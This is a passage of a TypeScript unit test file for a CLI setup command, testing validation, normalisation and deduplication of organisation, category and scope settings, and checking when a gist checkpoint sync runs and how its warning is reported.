    expect(mockUpdateConfig).toHaveBeenCalledWith({ projectCategories: [] });
    expect(result.settings.projectCategories).toBe('(empty)');
  });

  it('should handle valid preferredOrgs (lowercased)', async () => {
    const result = (await runSetup({ set: ['preferredOrgs=vercel,remix-run'] })) as SetupSetOutput;
    expect(mockUpdateConfig).toHaveBeenCalledWith({ preferredOrgs: ['vercel', 'remix-run'] });
    expect(result.settings.preferredOrgs).toBe('vercel, remix-run');
  });

  it('should warn when preferredOrgs contains slash (repo path)', async () => {
    const result = (await runSetup({ set: ['preferredOrgs=vercel/next.js,remix-run'] })) as SetupSetOutput;
    expect(mockUpdateConfig).toHaveBeenCalledWith({ preferredOrgs: ['remix-run'] });
    expect(result.warnings).toEqual(expect.arrayContaining([expect.stringContaining('looks like a repo path')]));
  });

  it('should warn for invalid org names in preferredOrgs', async () => {
    const result = (await runSetup({ set: ['preferredOrgs=valid-org,bad org!'] })) as SetupSetOutput;
    expect(mockUpdateConfig).toHaveBeenCalledWith({ preferredOrgs: ['valid-org'] });
    expect(result.warnings).toEqual(
      expect.arrayContaining([expect.stringContaining('not a valid GitHub organization name')]),
    );
  });

  it('should normalize preferredOrgs to lowercase and deduplicate', async () => {
    await runSetup({ set: ['preferredOrgs=Vercel,vercel,Remix-Run'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ preferredOrgs: ['vercel', 'remix-run'] });
  });

  it('should handle empty preferredOrgs value', async () => {
    const result = (await runSetup({ set: ['preferredOrgs='] })) as SetupSetOutput;
    expect(mockUpdateConfig).toHaveBeenCalledWith({ preferredOrgs: [] });
    expect(result.settings.preferredOrgs).toBe('(empty)');
  });

  it('should include projectCategories and preferredOrgs in setup prompts', async () => {
    mockGetStateManager.mockReturnValue({
      getState: vi.fn().mockReturnValue({ config: { ...DEFAULT_CONFIG, setupComplete: false } }),
      updateConfig: mockUpdateConfig,
      batch: (fn: () => void) => fn(),
    } as any);

    const result = (await runSetup({})) as SetupRequiredOutput;
    const settings = result.prompts.map((p) => p.setting);
    expect(settings).toContain('projectCategories');
    expect(settings).toContain('preferredOrgs');
  });

  it('should include new fields in setupComplete config output', async () => {
    mockGetStateManager.mockReturnValue({
      getState: vi.fn().mockReturnValue({
        config: {
          ...DEFAULT_CONFIG,
          projectCategories: ['devtools'],
          preferredOrgs: ['vercel'],
        },
      }),
      updateConfig: mockUpdateConfig,
      batch: (fn: () => void) => fn(),
    } as any);

    const result = await runSetup({});
    expect(result).toEqual(
      expect.objectContaining({
        setupComplete: true,
        config: expect.objectContaining({
          projectCategories: ['devtools'],
          preferredOrgs: ['vercel'],
          scope: [],
        }),
      }),
    );
  });

  it('should handle valid scope setting', async () => {
    const result = (await runSetup({ set: ['scope=beginner,intermediate'] })) as SetupSetOutput;
    expect(mockUpdateConfig).toHaveBeenCalledWith({ scope: ['beginner', 'intermediate'] });
    expect(result.settings.scope).toBe('beginner, intermediate');
  });

  it('should warn for invalid scope values', async () => {
    const result = (await runSetup({ set: ['scope=beginner,expert'] })) as SetupSetOutput;
    expect(mockUpdateConfig).toHaveBeenCalledWith({ scope: ['beginner'] });
    expect(result.warnings).toEqual(expect.arrayContaining([expect.stringContaining('Unknown issue scopes')]));
  });

  it('should clear scope when empty value provided', async () => {
    const result = (await runSetup({ set: ['scope='] })) as SetupSetOutput;
    expect(mockUpdateConfig).toHaveBeenCalledWith({ scope: undefined });
    expect(result.settings.scope).toBe('(empty — using labels only)');
  });

  it('should deduplicate scope values', async () => {
    await runSetup({ set: ['scope=beginner,beginner,intermediate'] });
    expect(mockUpdateConfig).toHaveBeenCalledWith({ scope: ['beginner', 'intermediate'] });
  });

  it('should include scope in setup prompts', async () => {
    mockGetStateManager.mockReturnValue({
      getState: vi.fn().mockReturnValue({ config: { ...DEFAULT_CONFIG, setupComplete: false } }),
      updateConfig: mockUpdateConfig,
      batch: (fn: () => void) => fn(),
    } as any);

    const result = (await runSetup({})) as SetupRequiredOutput;
    const settings = result.prompts.map((p) => p.setting);
    expect(settings).toContain('scope');
  });

  // scoreThreshold tests removed — field dropped in v3 schema

  describe('gist checkpoint (#1440)', () => {
    it('calls maybeCheckpoint exactly once per successful --set', async () => {
      await runSetup({ set: ['username=newuser', 'maxActivePRs=5'] });

      expect(mockMaybeCheckpoint).toHaveBeenCalledTimes(1);
      expect(mockMaybeCheckpoint).toHaveBeenCalledWith(expect.anything(), 'setup', expect.any(Function));
    });

    it('threads the checkpoint warning into gistSyncWarning when the Gist push fails', async () => {
      const warning = 'Gist checkpoint push failed after retry; the local mutation is saved';
      mockMaybeCheckpoint.mockResolvedValueOnce(warning);

      const result = (await runSetup({ set: ['username=newuser'] })) as SetupSetOutput;

      expect(result.success).toBe(true);
      expect(result.gistSyncWarning).toBe(warning);
    });

    it('omits gistSyncWarning entirely when the checkpoint succeeds', async () => {
      mockMaybeCheckpoint.mockResolvedValueOnce(null);

      const result = await runSetup({ set: ['username=newuser'] });

      expect(result).not.toHaveProperty('gistSyncWarning');
    });

    it('does not checkpoint when showing setup status (no --set)', async () => {
      await runSetup({});

      expect(mockMaybeCheckpoint).not.toHaveBeenCalled();
    });

    it('does not checkpoint when returning setup prompts', async () => {
      mockGetStateManager.mockReturnValue({
        getState: vi.fn().mockReturnValue({ config: { ...DEFAULT_CONFIG, setupComplete: false } }),
        updateConfig: mockUpdateConfig,
        batch: (fn: () => void) => fn(),
      } as any);

      await runSetup({});

      expect(mockMaybeCheckpoint).not.toHaveBeenCalled();
    });

    it('does not checkpoint when --set validation throws', async () => {
      await expect(runSetup({ set: ['unknownKey=value'] })).rejects.toThrow();

      expect(mockMaybeCheckpoint).not.toHaveBeenCalled();
    });
  });
});

describe('runCheckSetup', () => {
  beforeEach(() => {
    vi.clearAllMocks();
  });

  it('should return setup complete status', async () => {
    mockGetStateManager.mockReturnValue({
      isSetupComplete: vi.fn().mockReturnValue(true),
      getState: vi.fn().mockReturnValue({ config: { githubUsername: 'testuser' } }),
    } as any);

    const result = await runCheckSetup();

    expect(result).toEqual({
      setupComplete: true,
      username: 'testuser',
    });
  });

  it('should return setup incomplete status', async () => {
    mockGetStateManager.mockReturnValue({
      isSetupComplete: vi.fn().mockReturnValue(false),
      getState: vi.fn().mockReturnValue({ config: { githubUsername: '' } }),
    } as any);

    const result = await runCheckSetup();

    expect(result).toEqual({
      setupComplete: false,
      username: '',
    });
  });
});
